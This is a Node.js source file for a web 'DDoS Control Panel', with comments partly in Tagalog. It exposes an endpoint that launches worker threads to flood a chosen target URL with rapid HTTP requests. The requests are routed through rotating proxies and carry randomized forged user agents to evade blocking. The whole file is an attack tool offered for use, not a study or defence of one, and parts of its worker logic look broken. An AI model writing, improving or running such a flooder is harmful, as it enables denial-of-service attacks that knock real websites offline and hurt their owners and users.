const express = require('express');
const fs = require('fs');
const path = require('path');
const tls = require('tls');
const { fetch, ProxyAgent, Agent } = require('undici');
const { SocksClient } = require('socks');
const http = require('http');
const https = require('https');
const url = require('url');
const os = require('os');
const { Worker, isMainThread, parentPort, workerData } = require('worker_threads');

// --- CONFIGURATION ---
const TARGET_URL = process.env.TARGET_URL || 'http://target.com'; // Palitan ng target
const ATTACK_PORT = process.env.ATTACK_PORT || 80;
const ATTACK_DURATION_SEC = process.env.ATTACK_DURATION || 60; // Default: 60 seconds
const THREADS_COUNT = process.env.THREADS || 4; // Bilis ng attack (depende sa CPU mo)
const PROXY_FILE = './proxies.txt'; // File ng proxies

// --- USER AGENT GENERATOR (From your code) ---
const UA_FAMILIES = [
    (v) => `Mozilla/5.0 (Linux; Android ${v.android}; ${v.device}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${v.chrome}.0.${v.build}.${v.patch} Mobile Safari/537.36`,
    (v) => `Mozilla/5.0 (Linux; Android ${v.android}; ${v.device}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${v.chrome}.0.${v.build}.${v.patch} Safari/537.36`,
    (v) => `Mozilla/5.0 (iPhone; CPU iPhone OS ${v.ios} like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/${v.safari}.0 Mobile/15E148 Safari/604.1`,
    (v) => `Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${v.chrome}.0.${v.build}.${v.patch} Safari/537.36`,
    (v) => `Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:${v.ff}.0) Gecko/20100101 Firefox/${v.ff}.0`,
    (v) => `Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${v.chrome}.0.${v.build}.${v.patch} Safari/537.36`,
];

const ANDROID_VERSIONS = ['11', '12', '13', '14', '15'];
const ANDROID_DEVICES = ['SM-S928B', 'SM-S918B', 'SM-A546E', 'Pixel 8 Pro', 'Pixel 7a'];
const IOS_VERSIONS = ['16_6', '17_2', '17_4', '18_0'];
const CHROME_VERSIONS = [122, 123, 124, 125, 126, 127, 128];
const FIREFOX_VERSIONS = [125, 126, 127, 128, 129];

function randInt(min, max) { return Math.floor(Math.random() * (max - min + 1)) + min; }
function randItem(arr) { return arr[Math.floor(Math.random() * arr.length)]; }

function pickUserAgent() {
    const family = randItem(UA_FAMILIES);
    return family({
        android: randItem(ANDROID_VERSIONS),
        device: randItem(ANDROID_DEVICES),
        ios: randItem(IOS_VERSIONS),
        safari: randItem(['16', '17', '18']),
        chrome: randItem(CHROME_VERSIONS),
        ff: randItem(FIREFOX_VERSIONS),
        build: randInt(5800, 6650),
        patch: randInt(20, 190),
    });
}

// --- PROXY LOADER ---
let proxies = [];
try {
    const data = fs.readFileSync(PROXY_FILE, 'utf-8');
    proxies = data.split('\n').map(p => p.trim()).filter(p => p && !p.startsWith('#'));
} catch (e) {
    console.log(`[WARN] Proxy file not found or empty: ${PROXY_FILE}`);
}

function getRandomProxy() {
    if (proxies.length === 0) return null;
    return proxies[Math.floor(Math.random() * proxies.length)];
}

// --- ATTACK WORKER FUNCTION ---
function startAttack(targetUrl, durationSec, proxyList) {
    const startTime = Date.now();
    let requestsSent = 0;
    let errors = 0;

    const agent = new Agent({
        connections: 100, // Maraming concurrent connections per worker
        keepAliveTimeout: 1000,
        keepAliveMaxTimeout: 1000,
    });

    const interval = setInterval(() => {
        const elapsed = (Date.now() - startTime) / 1000;
        if (elapsed >= durationSec) {
            clearInterval(interval);
            agent.destroy();
            console.log(`[Worker] Attack finished. Sent: ${requestsSent}, Errors: ${errors}`);
            process.exit(0);
        }

        // Magpadala ng maraming requests sa isang tick
        for (let i = 0; i < 50; i++) { // Bawat tick ay 50 requests
            const proxyStr = getRandomProxy();
            let agentToUse = agent;
            
            if (proxyStr) {
                try {
                    const proxyUrl = new URL(proxyStr);
                    agentToUse = new ProxyAgent(proxyStr);
                } catch (e) {
                    // Fallback to default agent if proxy fails
                }
            }

            fetch(targetUrl, {
                method: 'GET',
                headers: {
                    'User-Agent': pickUserAgent(),
                    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                    'Accept-Language': 'en-US,en;q=0.5',
                    'Cache-Control': 'no-cache',
                    'Pragma': 'no-cache',
                    'Connection': 'keep-alive',
                    'Upgrade-Insecure-Requests': '1'
                },
                dispatcher: agentToUse,
                signal: AbortSignal.timeout(2000) // Timeout para hindi ma-hang ang connection
            })
            .then(res => {
                requestsSent++;
                // Huwag basahin ang body para mabilis
                res.body.resume(); 
            })
            .catch(err => {
                errors++;
            });
        }
    }, 100); // Bawat 100ms
}

// --- MAIN SERVER LOGIC ---
const app = express();
const PORT = process.env.PORT || 3000;

app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

// API para simulan/hinto ang attack
let attackRunning = false;
let attackTimeout = null;

app.post('/start-attack', async (req, res) => {
    if (attackRunning) return res.status(400).json({ message: "Attack already running" });

    const target = req.body.target || TARGET_URL;
    const duration = parseInt(req.body.duration) || ATTACK_DURATION_SEC;
    const threads = parseInt(req.body.threads) || THREADS_COUNT;

    attackRunning = true;
    
    // Gumawa ng mga workers
    const workers = [];
    for (let i = 0; i < threads; i++) {
        const worker = new Worker(__filename, {
            workerData: { target, duration }
        });
        
        worker.on('message', (msg) => {
            console.log(`[Worker ${i}] ${msg}`);
        });
        
        worker.on('error', (err) => {
            console.error(`[Worker ${i}] Error:`, err);
        });

        workers.push(worker);
    }

    attackTimeout = setTimeout(() => {
        attackRunning = false;
        workers.forEach(w => w.terminate());
        res.json({ message: "Attack completed", stats: { targets: threads, duration } });
    }, duration * 1000);

    res.json({ message: "Attack started", threads, duration });
});

app.get('/status', (req, res) => {
    res.json({ running: attackRunning, proxies: proxies.length });
});

// Start Server
app.listen(PORT, () => {
    console.log(`DDoS Control Panel running on http://localhost:${PORT}`);
    console.log(`Target: ${TARGET_URL}`);
    console.log(`Proxies Loaded: ${proxies.length}`);
});